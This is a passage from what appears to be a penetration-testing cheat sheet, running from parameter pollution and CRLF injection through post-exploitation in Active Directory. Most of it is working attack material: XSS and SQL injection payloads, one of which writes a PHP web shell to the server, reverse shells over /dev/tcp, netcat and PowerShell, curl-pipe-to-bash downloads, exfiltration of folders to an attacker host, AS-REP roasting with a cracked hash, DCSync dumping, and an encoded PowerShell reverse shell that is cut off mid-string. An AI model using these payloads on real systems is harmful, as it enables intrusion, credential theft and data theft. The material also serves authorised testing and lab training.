"email":["victim@gmail.com","hacker@gmail.com"]
"email":{"victim@gmail.com","hacker@gmail.com"}
email=hacker%40gmail.com,victim%40gmail.com
email=hacker%40gmail.com%20victim%40gmail.com
email=hacker%40gmail.com&email=victim%40gmail.com
email[]=hacker%40gmail.com&email[]=victim%40gmail.com
email=victim%40gmail.com,hacker%40gmail.com
email=victim%40gmail.com%20hacker%40gmail.com
email=victim%40gmail.com&email=hacker%40gmail.com
email[]=victim%40gmail.com&email[]=hacker%40gmail.com
```

To generate the above output, run [param_pollution.py](./scripts/param_pollution.py):

```shell
python3 param_pollution.py -n email -i victim@gmail.com -t hacker@gmail.com
```

---

### HTTP Response Splitting

**[`^        back to top        ^`](#overview)**

Also known as CRLF injection. CRLF refers to carriage return (`ASCII 13`, `\r`) and line feed (`ASCII 10`, `\n`).

When encoded, `\r` refers to `%0D` and `\n` refers to `%0A`.

Fixate a session cookie:

```shell
somesite.com/redirect.asp?origin=somesite.com%0D%0ASet-Cookie:%20ASPSESSION=123456789
```

Open redirect:

```shell
somesite.com/home.php?marketing=winter%0D%0ALocation:%20https%3A%2F%2Fgithub.com
```

Session fixation and open redirection are one of many techniques used in combination with HTTP response splitting. Search the Internet for more techniques.

---

### Cross-Site Scripting (XSS)

**[`^        back to top        ^`](#overview)**

Simple cross-site scripting (XSS) payloads:

```html
<script>alert(1)</script>

<script src="https://myserver.com/xss.js"></script>

<img src="https://github.com/favicon.ico" onload="alert(1)">
```

Hosting JavaScript on [Pastebin](https://pastebin.com) won't work because Pastebin always returns `text/plain` content type.

Find out more about reflected and stored cross-site scripting (XSS) attacks, as well as cross-site request forgery (XSRF/CSRF) attacks in project at [ivan-sincek/xss-catcher](https://github.com/ivan-sincek/xss-catcher).

Valid RFC emails with embedded XSS:

```html
user+(<script>alert(1)</script>)@somedomain.com

user@somedomain(<script>alert(1)</script>).com

"<script>alert(1)</script>"@somedomain.com
```

---

### SQL Injection

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. The following payloads were tested on MySQL database. Note that MySQL requires a whitespace character between the comment symbol and the next character.**
>
> 2. If you need to URL encode the whitespace character, use `%20` or `+` instead.
>
> 3. Try to produce database errors by injecting a single-quote, back-slash, double-hyphen, forward-slash, or period.
>
> 4. Always make sure to properly close the surrounding code.
>
> 5. Read this OWASP [article](https://owasp.org/www-community/attacks/SQL_Injection_Bypassing_WAF) to learn how to bypass WAF.

---

Boolean-based SQLi:

```shell
' OR 1=1-- 

' OR 1=2-- 
```

---

Union-based SQLi:

```shell
' UNION SELECT 1,2,3,4-- 

' UNION SELECT NULL,NULL,NULL,NULL-- 

' UNION SELECT 1,concat_ws('|',database(),current_user(),version()),3,4-- 

' UNION SELECT 1,concat_ws('|',table_schema,table_name,column_name,data_type,character_maximum_length),3,4 FROM information_schema.columns-- 

' UNION SELECT 1,load_file('..\\..\\apache\\conf\\httpd.conf'),3,4-- 
```

If using, e.g., `1,2,3,4` does not work, try using `NULL,NULL,NULL,NULL` respectively.

Use the union-based SQLi only when you are able to use the same communication channel to both launch the attack and gather results.

The goal is to determine the exact number of columns in the SQL query and to figure out which of them are shown back to the user.

Another way to determine the exact number of columns is by using, e.g., `' ORDER BY 1-- `, where `1` is the column number used for sorting – incrementing it by one on each try.

---

Time-based SQLi:

```shell
' AND (SELECT 1 FROM (SELECT sleep(2)) test)-- 

' AND (SELECT 1 FROM (SELECT CASE user() WHEN 'root@127.0.0.1' THEN sleep(2) ELSE sleep(0) END) test)-- 

' AND (SELECT 1 FROM (SELECT CASE substring(current_user(),1,1) WHEN 'r' THEN sleep(2) ELSE sleep(0) END) test)-- 

' AND (SELECT CASE substring(password,1,1) WHEN '$' THEN sleep(2) ELSE sleep(0) END FROM users WHERE id = 1)-- 

' AND IF(version() LIKE '5%',sleep(2),sleep(0))-- 
```

Use the time-based SQLi when you are not able to see the results.

---

Check for the existance/correctness:

```shell
' AND (SELECT 'exists' FROM users) = 'exists

' AND (SELECT 'exists' FROM users WHERE username = 'administrator') = 'exists

' AND (SELECT 'correct' FROM users WHERE username = 'administrator' AND length(password) < 8 ) = 'correct

' AND (SELECT CASE substring(password,1,1) WHEN '$' THEN to_char(1/0) ELSE 'correct' END FROM users WHERE username = 'administrator') = 'correct

'||(SELECT CASE substring(password,1,1) WHEN '$' THEN to_char(1/0) ELSE '' END FROM users WHERE username = 'administrator')||'
```

---

Inject a [simple PHP web shell](https://github.com/kraloveckey/ghostpack-binaries/blob/main/php-reverse-shell/src/web/simple_php_web_shell_get.php) based on HTTP GET request:

```shell
' UNION SELECT '', '', '', '<?php if(isset($_GET["command"])){echo shell_exec($_GET["command"]);} ?>' INTO DUMPFILE '..\\..\\htdocs\\backdoor.php'-- 

' UNION SELECT '', '', '', '<?php $p="command";$o=null;if(isset($_SERVER["REQUEST_METHOD"])&&strtolower($_SERVER["REQUEST_METHOD"])==="get"&&isset($_GET[$p])&&($_GET[$p]=trim($_GET[$p]))&&strlen($_GET[$p])>0){$o=@shell_exec("($_GET[$p]) 2>&1");if($o===false){$o="ERROR: The function might be disabled.";}else{$o=str_replace("<","&lt;",$o);$o=str_replace(">","&gt;",$o);}} ?><!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>Simple PHP Web Shell</title><meta name="viewport" content="width=device-width, initial-scale=1.0"></head><body><pre><?php echo $o;unset($o);unset($_GET[$p]); ?></pre></body></html>' INTO DUMPFILE '..\\..\\htdocs\\backdoor.php'-- 
```

> [!NOTE]
> To successfully inject a web shell, the current database user must have a write permission.

---

### sqlmap

**[`^        back to top        ^`](#overview)**

Inject SQL code into request parameters:

```shell
sqlmap -a -u somesite.com/index.php?username=test&password=test

sqlmap -a -u somesite.com/index.php --data username=test&password=test

sqlmap -a -u somesite.com/index.php --data username=test&password=test -p password
```

Check the site for SQL injection via the `list[fullordering]` parameter using the most aggressive settings, and if a vulnerability is found, extract the list of databases:

```shell
sqlmap -u "http://<host>/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent --dbs -p list[fullordering]
```

Check SQL Injection in `Nagios`:

```shell
sqlmap -u "https://<host>//nagiosxi/admin/banner_message-ajaxhelper.php?action=acknowledge_banner_message&id=3&token=1ec86e6d63a7db533923217f3db57a35a244e800" --level 5 --risk 3 -p id
```

Pull nagios the database:

```shell
sqlmap -u "https://<host>//nagiosxi/admin/banner_message-ajaxhelper.php?action=acknowledge_banner_message&id=3&token=`curl -ksX POST https://<host>/nagiosxi/api/v1/authenticate -d "username=svc&password=XjH7VCehowpR1xZB&valid_min=500" | awk -F'"' '{print$12}'`" --level 5 --risk 3 -p id --batch -D nagiosxi --dump
```

| Option | Description |
| --- | --- |
| -u | Target URL |
| -H | Extra HTTP header |
| --data | Data string to be sent through POST |
| --cookie | HTTP Cookie header value |
| --proxy | Use a proxy to connect to the target URL (protocol://host:port) |
| -p | Testable parameter(s) |
| --level | Level of tests to perform (1-5, default: 1) |
| --risk | Risk of tests to perform (1-3, default: 1) |
| -a | Retrieve everything |
| -b | Retrieve DBMS banner |
| --dump-all | Dump all DBMS databases tables entries |
| --os-shell | Prompt for an interactive operating system shell |
| --os-pwn | Prompt for an OOB shell, Meterpreter, or VNC |
| --sqlmap-shell | Prompt for an interactive sqlmap shell |
| --wizard | Simple wizard interface for beginner users |
| --dbms | To do. |

---

### dotdotpwn

**[`^        back to top        ^`](#overview)**

Traverse a path (e.g., `somesite.com/../../../etc/passwd`):

```shell
dotdotpwn -q -m http -S -o windows -f /windows/win.ini -k mci -h somesite.com

dotdotpwn -q -m http -o unix -f /etc/passwd -k root -h somesite.com

dotdotpwn -q -m http-url -o unix -f /etc/hosts -k localhost -u 'https://somesite.com/index.php?file=TRAVERSAL'
```

Try to prepend a protocol such as `file://`, `gopher://`, `dict://`, `php://`, `jar://`, `ftp://`, `tftp://`, etc., to the file path; e.g, `file://TRAVERSAL`.

Check some additional directory traversal tips at [swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Directory%20Traversal/README.md). Credits to the author!

| Option | Description |
| --- | --- |
| -m | Module (http, http-url, ftp, tftp payload, stdout) |
| -h | Hostname |
| -O | Operating System detection for intelligent fuzzing (nmap) |
| -o | Operating System type if known ("windows", "unix", or "generic") |
| -d | Depth of traversals (default: 6) |
| -f | Specific filename (default: according to OS detected) |
| -S | Use SSL for HTTP and Payload module (not needed for http-url) |
| -u | URL with the part to be fuzzed marked as TRAVERSAL |
| -k | Text pattern to match in the response |
| -p | Filename with the payload to be sent and the part to be fuzzed marked with the TRAVERSAL keyword |
| -x | Port to connect (default: HTTP=80; FTP=21; TFTP=69) |
| -U | Username (default: 'anonymous') |
| -P | Password (default: 'dot(at)dot.pwn') |
| -M | HTTP Method to use when using the 'http' module (GET, POST, HEAD, COPY, MOVE, default: GET) |
| -b | Break after the first vulnerability is found |
| -C | Continue if no data was received from host |

---

### Web Shells

**[`^        back to top        ^`](#overview)**

Find out more about PHP shells in project at [ghostpack-binaries/php-reverse-shell](https://github.com/kraloveckey/ghostpack-binaries/tree/main/php-reverse-shell).

Find out more about Java/JSP shells in project at [ivan-sincek/java-reverse-tcp](https://github.com/ivan-sincek/java-reverse-tcp).

---

### Send a Payload With Python

**[`^        back to top        ^`](#overview)**

Find out how to generate a reverse shell payload for Python and send it to the target machine in project at [ivan-sincek/send-tcp-payload](https://github.com/ivan-sincek/send-tcp-payload).

---

### SMTP

Enum Users:

```shell
nc -vn target 25
VRFY User_to_test
VRFY root
answer = 252 2.0.0 root means That this user Exist here.
VRFY bla
answer = 550 5.1.1 means that bla doesn't exist here.
```

Reading emails using telnet:

```shell
telnet Ip_target port
```

```shell
$ telnet 172.20.10.2 110
USER username
PASS password

list

retr 1
```

---

## 4. Post Exploitation

**[`^        back to top        ^`](#overview)**

### 4.1 Useful Websites

**[`^        back to top        ^`](#overview)**

* [swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
* [lolbas-project.github.io](https://lolbas-project.github.io)
* [gtfobins.org](https://gtfobins.org/)
* [ghostpack-binaries](https://github.com/kraloveckey/ghostpack-binaries)

---

### Generate a Reverse Shell Payload

**[`^        back to top        ^`](#overview)**

Use [calebstewart/pwncat](https://github.com/calebstewart/pwncat):

```shell
pip install pwncat-cs
Listener: pwncat-cs 192.168.1.1 4444
(To change from pwncat shell to local shell, use Ctrl+D)
```

Also use [`Reverse Shell Generator`](https://www.revshells.com/) or options below.

```shell
bash -c "bash -i >& /dev/tcp/<host>/4444 0<&1"
```

```shell
/bin/bash -c 'exec bash -i &>/dev/tcp/<host>/4444 <&1'
```

```shell
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc <host> 4444 >/tmp/f
```

Create Linux payload:

```shell
echo "bash -c 'bash -i >& /dev/tcp/<host>/4444 0<&1'" | base64
echo "bash -c 'bash -i >& /dev/tcp/<host>/4444 0>&1'" > shell.sh
```

Create powershell payload:

```shell
echo -n '$client = New-Object System.Net.Sockets.TCPClient("REMOTE_IP",REMOTE_PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()' | iconv -f UTF8 -t UTF16LE | base64
```

Execute it:

```shell
?cmd=powershell -e payload
```

Create PHP payload:

```php
@php
system("curl http://<host>:8081/rev.sh|bash");
@endphp
```

Or use [`MSFVenom Payloads`](#generate-a-reverse-shell-payload-via-msfvenom).

---

#### Generate a Reverse Shell Payload via MSFVenom

**[`^        back to top        ^`](#overview)**

Find out how to generate a reverse shell payload for Windows OS, Linux OS, PHP, Java and send it to the target machine in project at [MSFVenom Payloads](msfvenom-payloads.md).

---

### PowerShell Encoded Command

**[`^        back to top        ^`](#overview)**

To generate a PowerShell encoded command from a PowerShell script, run the following PowerShell command:

```pwsh
[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes([IO.File]::ReadAllText($script)))
```

To run the PowerShell encoded command, run the following command from either PowerShell or Command Prompt:

```pwsh
PowerShell -ExecutionPolicy Unrestricted -NoProfile -EncodedCommand $command
```

To decode a PowerShell encoded command, run the following PowerShell command:

```pwsh
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($command))
```

Find out more about PowerShell reverse and bind TCP shells in project at [ivan-sincek/powershell-reverse-tcp](https://github.com/ivan-sincek/powershell-reverse-tcp).

---

### Basics

**[`^        back to top        ^`](#overview)**

#### Stabilizing Linux Shell

**[`^        back to top        ^`](#overview)**

```shell
script /dev/null -c bash
CTRL+Z
stty raw -echo; fg
reset
screen
```

---

#### Port Forwarding

**[`^        back to top        ^`](#overview)**

##### SSH Port Forwarding

Proxy `8080` port from remote machine `<host>` to `localhost`:

```shell
ssh -L 8080:localhost:8080 username@<host>
```

Proxy `80` port from remote machine `10.10.10.10` to `localhost`:

```shell
ssh -N -L 80:localhost:80 username@10.10.10.10 -C
```

---

##### sshuttle

**[`^        back to top        ^`](#overview)**

Creating VPN tunnel through ssh to any subnet:

```shell
sshuttle -e "ssh <-i id_rsa_priv.key>" -r  user@tunnel_ip <subnet/CIDR> <Another_subnet/CIDR> &
sshuttle -e "ssh -i bob.key" -r  bob@10.0.1.1 192.168.1.0/24 192.168.25.0/24 &
```

---

##### chisel

**[`^        back to top        ^`](#overview)**

```shell
./chisel server -p 8000 --reverse #Server -- Attacker
./chisel client 10.10.16.3:8000 R:100:172.17.0.1:100 #Client -- Victim
```

For example, there is port 8083. Proxy it to see what it does. Choose chisel, which has a more stable speed.

```shell
$ wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_windows_amd64.gz
$ gzip -d chisel_1.9.1_windows_amd64.gz
$ mv chisel_1.9.1_windows_amd64 chisel.exe
$ chisel server --port 1133 --reverse
2024/02/21 13:24:22 server: Reverse tunnelling enabled
2024/02/21 13:24:22 server: Fingerprint c/HoJKuWS5e8QfRNRVjGpXQE5Nw5gSXLEFbzFried5M=
2024/02/21 13:24:22 server: Listening on http://0.0.0.0:1133


meterpreter > upload chisel.exe
meterpreter > shell
Process 5604 created.
Channel 3 created.
Microsoft Windows [Version 10.0.20348.2322]
(c) Microsoft Corporation. All rights reserved.

C:\Users\tstark>.\chisel.exe client REMOTE_IP:1133 R:8083:127.0.0.1:8083
.\chisel.exe client REMOTE_IP:1133 R:8083:127.0.0.1:8083
2024/02/21 09:08:16 client: Connecting to ws://REMOTE_IP:1133
2024/02/21 09:08:18 client: Connected (Latency 156.9429ms)
```

For Linux:

```shell
./chisel client REMOTE_IP:1133 R:8083:127.0.0.1:8083
```

The proxy came out successfully, then open it and take a look: `http://127.0.0.1:8083/`.

---

##### socat

**[`^        back to top        ^`](#overview)**

On victim:

```shell
socat tcp-listen:8080,reuseaddr,fork tcp:localhost:9200 &
```

---

##### Netcat Portfwd

**[`^        back to top        ^`](#overview)**

On victim:

```shell
nc -nlvp 8080 -c "nc localhost 1234"
```

---

##### Meterpreter Portfwd

**[`^        back to top        ^`](#overview)**

Proxy port from remote machine to local via `Meterpreter` session:

```shell
(Meterpreter 2)(C:\Windows\system32) > portfwd add -l 9200 -p 9200 -r 127.0.0.1
[*] Forward TCP relay created: (local) :9200 -> (remote) 127.0.0.1:9200
```

---

##### ligolo-ng

**[`^        back to top        ^`](#overview)**

* [nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Prepare tunnel interface:

```shell
ip tuntap add user $(whoami) mode tun ligolo
```

```shell
ip link set ligolo up
```

Setup proxy on attacker machine:

```shell
./proxy -laddr <LHOST>:443 -selfcert
```

Setup agent on target machine:

```shell
./agent -connect <LHOST>:443 -ignore-cert
```

Configure session:

```shell
ligolo-ng » session
```

```shell
[Agent : user@target] » ifconfig
```

```shell
ip r add 172.16.1.0/24 dev ligolo
```

```shell
[Agent : user@target] » start
```

Port Forwarding:

```shell
[Agent : user@target] » listener_add --addr 0.0.0.0:<LPORT> --to <LHOST>:80 --tcp 
[Agent : user@target] » listener_add --addr <RHOST>:<LPORT> --to <LHOST>:<LPORT> --tcp
```

---

#### Transferring Files Windows

**[`^        back to top        ^`](#overview)**

cmd:

```pwsh
iwr -uri "http://10.10.10.10:8080/shell.exe" -outfile "shell.exe"

wget -O shell.exe 10.10.10.10:8000/shell.exe

certutil -urlcache -f  http://10.10.10.10:8000/shell.exe C:\inetpub\shell.exe
```

Powershell:

```pwsh
Invoke-WebRequest http://10.10.10.10:8000/shell.exe -OutFile shell.exe

powershell "(new-object System.Net.WebClient).Downloadfile('http://10.10.10.10:8000/shell.exe', 'shell.exe')"

powershell "IEX(New-Object Net.WebClient).DownloadString('http://10.10.10.10:8000/something.ps1')"
```

via SMB:

```shell
# On attacker
python3 /usr/share/doc/python3-impacket/examples/smbserver.py kali .

# On target
copy \\10.10.10.10\kali\reverse.exe C:\PrivEsc\reverse.exe
```

#### Transferring Files Linux

**[`^        back to top        ^`](#overview)**

```shell
wget http://10.10.10.10:8000/some.sh

curl -o some.sh http://10.10.10.10:8000/some.sh
```

via base64:

```shell
cat shell.sh | base64 -w 0   # On attacker
echo <base64encoded> | base64 -d > shell.sh   # On target
```

via scp:

```shell
scp some.sh user@10.10.10.10:/tmp/some.sh   # On attacker
```

---

### Exfiltrating Data

**[`^        back to top        ^`](#overview)**

---

#### Linux Exfiltrating Data

**[`^        back to top        ^`](#overview)**

On kali:

```shell
nc -nlvp 80 > datafolder.tmp
```

On target:

```shell
tar zcf - /tmp/datafolder | base64 | dd conv=ebcdic > /dev/tcp/10.10.10.10/80
```

On kali:

```shell
dd conv=ascii if=datafolder.tmp | base64 -d > datafolder.tar
tar xf datafolder.tar
```

---

#### SSH Exfiltrating Data

**[`^        back to top        ^`](#overview)**

On target:

```shell
tar zcf - /tmp/datafolder | ssh root@<attacker_ip> "cd /tmp; tar zxpf -"
```

On kali:

```shell
cd /tmp/datafolder
```

---

#### Windows Exfiltrating Data

**[`^        back to top        ^`](#overview)**

Via SMB server:

```shell
python3 /usr/share/doc/python3-impacket/examples/smbserver.py -username user -password pass share . -smb2support  # On kali
net use \\10.10.16.5\share /u:user pass   # On victim
copy C:\Users\user\Desktop\somefile.txt \\10.10.16.5\share\somefile.txt   # On victim
```

Via `pscp`:

```shell
pscp Administrator@10.10.10.10:/Users/Administrator/Downloads/something.txt
```

---

### Active Directory and Windows Lateral Movement

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. [ghostpack-binaries](https://github.com/kraloveckey/ghostpack-binaries) – the collection of scripts, precompiled binaries for GhostPack, security tools and red team utilities.
>
> 2. [WinPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS) – Windows Privilege Escalation Awesome Scripts.
>
> 3. [PrivescCheck](https://github.com/itm4n/PrivescCheck) – Quickly identify common Windows vulnerabilities and configuration issues that are not necessarily covered by public security standards, and collect useful information for exploitation and post-exploitation tasks.
>
> 4. [WES-NG](https://github.com/bitsadmin/wesng) is a tool based on the output of Windows' systeminfo utility which provides the list of vulnerabilities the OS is vulnerable to, including any exploits for these vulnerabilities.
> 
> 5. Check the Local Windows Privilege Escalation checklist from [book.hacktricks.wiki](https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html).
>
> 6. Check more information about how to exploit found misconfigurations in [book.hacktricks.wiki](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html).

---

#### ASREPRoast

**[`^        back to top        ^`](#overview)**

`AS-REP Roasting` to get user hashes:

```shell
$ impacket-GetNPUsers <host>/ -usersfile users.txt -outputfile outputusers.txt -dc-ip <host> -no-pass

$ cat outputusers.txt
$krb5asrep$23$jmontgomery@<DOMAIN>:7d8cc128c583c382aef2a6fa2d4ec321$cb396eb66b794e5e909d71ffa4cd6685dde517e4b96e493c8e659f0e3ba3115fa7efea11ec14040a382676bd5c37911354af87397d9bd91882c7127304c2194fba95c7f83e15473ace5ec5769f7711d54f91c51b75510b725348e8b78761874a4e54057056c599d94a491a6c9c347221e7215bb99cc528bbeb530293866662b9c23a13981ce41dc105f1a1d331ad818f547cb21fe3e24bc27ba18558cd002a258603b56709bf9670fff20af3bc0a1e8bbde3106439fb27427ddebe4a91cfa09cdfa8642a230f9cd6ea06d331b5d91435235bafaeaeb5200c75b110643f58cb53a0c4
$krb5asrep$23$lbradford@<DOMAIN>:1ed6777b1a90024c90cb66b7d3fc3578$8eef92a40e9c405e101e8383169fa8db91202010db8d64a242ab0ec9914d0a17f394b519b3ef8bb138faaba0fb85b91521d0629af96b66eae6e50eed31a9629753ca7f875b803a8546cd368010f40f11a2937576d4129380ec9edfafc18b3e2f2414a08747ba6d3e963a3dfa100dc48d1fb2cec6132343e9bc4bba7aed44ee7e259f24eda2e69ccd93a754133fd133028598f72c6c6d04fc0b9c029e1504454cbc6c2d5cb22f4549810b9b5694d23f6a8726ccbebdb07820bda7ff181dc16c65bdfb375c971833562f6c4efc44fd6a338ad0c2f9d9a30eabc6809ab8a5ef7b9f0a85
$krb5asrep$23$mlowe@<DOMAIN>:8d268a1ce5040c77262d6fb3e00dd850$4ccd13bd24c517bcc0d6a8aee6030dcec36cdf7ef347b5bace1633fde2438bf675fc57451df849641b5ac4ee13eb603b3a4aa48bff9aee0c7803d9173b3f55289f6ff9cd26a26b9b568e4c72e4c1f78368b9ad28fe0c5a4992c6ac8f347414f19474366bbfe8ae5260e205b08c589d2dbc7adb7ebbc3827cd0071f3e78bf4167c310a4a2514ac044d0540b5d9ba546b19d4f34062f68df5935b9af9f5cff893ceba13c34d452f23249a56e0cc39adc239fad13e6775c8d10541e0ed59594971e7b0f0e792c0b982cd00d4c90fb9aea9d1e44e6ad81a8fa38b2b370b00f241040a106
```

Get three hashes. Use [hashcat](#hashcat):

```shell
$ hashcat -m 18200 outputusers.txt /usr/share/wordlists/rockyou.txt

$krb5asrep$23$jmontgomery@<DOMAIN>:7d8cc128c583c382aef2a6fa2d4ec321$cb396eb66b794e5e909d71ffa4cd6685dde517e4b96e493c8e659f0e3ba3115fa7efea11ec14040a382676bd5c37911354af87397d9bd91882c7127304c2194fba95c7f83e15473ace5ec5769f7711d54f91c51b75510b725348e8b78761874a4e54057056c599d94a491a6c9c347221e7215bb99cc528bbeb530293866662b9c23a13981ce41dc105f1a1d331ad818f547cb21fe3e24bc27ba18558cd002a258603b56709bf9670fff20af3bc0a1e8bbde3106439fb27427ddebe4a91cfa09cdfa8642a230f9cd6ea06d331b5d91435235bafaeaeb5200c75b110643f58cb53a0c4:Midnight_121
```

---

#### bloodyAD

**[`^        back to top        ^`](#overview)**

Add the USERNAME to the `ServiceMgmt` group, using bloody:

```shell
bloodyAD -u AUTH_USERNAME -p 'PASSWORD' -d <domain> --host IP add groupMember SERVICEMGMT USERNAME
[+] USERNAME added to SERVICEMGMT
```

Give USERNAME `GenericAll` permissions on the OU and then change the `winrm_svc` user's password to a different.

```shell
bloodyAD -d <domain> -u AUTH_USERNAME -p 'PASSWORD' --host dc01.<host> add genericAll 'OU=SERVICE USERS,DC=REBOUND,DC=HTB' USERNAME
[+] USERNAME has now GenericAll on OU=SERVICE USERS,DC=REBOUND,DC=HTB

bloodyAD -d <domain> -u AUTH_USERNAME -p 'PASSWORD' --host dc01.<host> set password winrm_svc '#Test00#'
[+] Password changed successfully!
```

---

#### Bloodhound

**[`^        back to top        ^`](#overview)**

Bloodhound using for get useful information about domain:

```shell
ntpdate -s dc01.<host>
bloodhound-python -u USERNAME -p 'PASSWORD' -ns IP -d <host> -c All
```

---

#### CrackMapExec

**[`^        back to top        ^`](#overview)**

> [!NOTE]
> 1. This package is a swiss army knife for pentesting Windows/Active Directory environments.
>
> 2. From enumerating logged on users and spidering SMB shares to executing psexec style attacks, auto-injecting Mimikatz/Shellcode/DLL’s into memory using Powershell, dumping the NTDS.dit and more.
>
> 3. Additionally, a database is used to store used/dumped credentals. It also automatically correlates Admin credentials to hosts and vice-versa allowing you to easily keep track of credential sets and gain additional situational awareness in large environments.

```shell
apt install -y libssl-dev libffi-dev python-dev build-essential
git clone --recursive https://github.com/byt3bl33d3r/CrackMapExec
cd CrackMapExec
poetry install
cp /root/.cme/workspaces/default/smb.db ~/cme_smb.bak
rm -f /root/.cme/workspaces/default/smb.db
poetry run crackmapexec smb <host> -u guest -p '' --shares --rid-brute 10000
poetry run crackmapexec smb <host> -u anonymous -p "" --rid-brute
poetry run crackmapexec smb <host> -u users.txt -p passwords.txt
```

Using the Password spraying, you can find all users also has this password:

```shell
poetry run crackmapexec smb <host> -u users.txt -p 'PASSWORD' --continue-on-success
```

Use the username dictionary you have obtained to try `ASREPRoast`:

```shell
poetry run crackmapexec ldap <host> -u users.txt -p '' --asreproast output.txt
```

---

#### DCSync

**[`^        back to top        ^`](#overview)**

There is a technique that allows to bypass (`The Account is sensitive and cannot be delegated`) it with RBCD (`Resource-based Constrained Delegation`):

```shell
ntpdate -s dc01.<domain>
getTGT.py -dc-ip "dc01.<domain>" <domain>/'delegator$' -hashes ':8689904d05752e977a546e201d09e724'
export KRB5CCNAME=delegator\$.ccache

ntpdate -s dc01.<domain>
rbcd.py '<domain>/delegator$' -delegate-to 'delegator$' -delegate-from ldap_monitor -use-ldaps -action write -k -no-pass -dc-ip <host> -debug

ntpdate -s dc01.<domain>
getTGT.py -dc-ip "dc01.<domain>" "<domain>"/'ldap_monitor':'PASSWORD'
export KRB5CCNAME=ldap_monitor.ccache

ntpdate -s dc01.<domain>
getST.py -spn "browser/dc01.<domain>" -impersonate "dc01$" "<domain>/ldap_monitor" -k -no-pass
export KRB5CCNAME=./delegator\$@dc01.<domain>.ccache

ntpdate -s dc01.<domain>
getST.py -spn 'http/dc01.<domain>' -impersonate 'dc01$' -additional-ticket 'dc01$.ccache' '<domain>/delegator$' -k -no-pass
export KRB5CCNAME=dc01\$.ccache

ntpdate -s dc01.<domain>
secretsdump.py -no-pass -k dc01.<domain> -just-dc-ntlm
```

DCSync is a technique that impersonates a DC by simulating a replication process. secretsdump.py tool is used to carry out this type of attack. It sends an `IDL_DRSGetNCChanges` request to the `DRSUAPI` to replicate LDAP directory objects in a given naming context (NC), in order to retrieve Kerberos keys and the secrets contained in the `NTDS.DIT` database.

We can now retrieve the NT hashes of all domain accounts, as we have `dcsync` rights (`DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`):

```shell
secretsdump.py -no-pass -k dc01.<domain> -just-dc-ntlm
```

---

#### dcom-exec

**[`^        back to top        ^`](#overview)**

> [!TIP]
> Use `https://book.hacktricks.xyz/windows-hardening/lateral-movement/dcom-exec` on Windows machine.

```pwsh
$ runas /user:<domain>\svc_openfire /netonly powershell
```

Then:

```pwsh
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.X.X"))

# or

[activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.application","10.10.X.X")).Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c ping 10.10.X.X","7")
```

Use `dcomexec` with `-silentcommand` option to get shell for `svc_openfire` user. For reverse shell use `https://www.revshells.com/` and `PowerShell#3(Base64)`, `OS Windows`:

```shell
$ impacket-dcomexec -object MMC20 <domain>/svc_openfire:'!@#$%^&*(1qazxsw'@<host> 'cmd.exe /c powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA2AC4AMwA5ACIALAA0ADQANAA0ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAe